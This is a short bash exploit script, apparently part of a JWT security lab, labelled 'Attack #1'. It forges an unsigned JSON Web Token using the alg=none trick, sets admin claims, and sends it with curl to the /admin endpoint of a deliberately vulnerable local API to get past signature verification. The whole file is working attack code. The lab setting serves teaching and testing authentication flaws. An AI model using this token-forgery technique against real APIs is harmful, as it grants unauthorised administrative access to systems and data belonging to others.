#!/usr/bin/env bash
# Attack #1 — alg=none bypass
# Target: vulnerable-api (default :4000)
# Goal: access /admin without valid signature.
set -euo pipefail
BASE="${BASE:-http://localhost:4000}"

b64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }

HEADER=$(printf '{"alg":"none","typ":"JWT"}' | b64url)
NOW=$(date +%s)
EXP=$((NOW + 3600))
PAYLOAD=$(printf '{"sub":"admin","role":"admin","iat":%s,"exp":%s,"iss":"jwtseclab-vuln","aud":"jwtseclab-clients"}' "$NOW" "$EXP" | b64url)
TOKEN="${HEADER}.${PAYLOAD}."   # empty signature

echo "[+] Forged token:"
echo "$TOKEN"
echo
echo "[+] Calling /admin:"
curl -sS -H "Authorization: Bearer ${TOKEN}" "${BASE}/admin"
echo
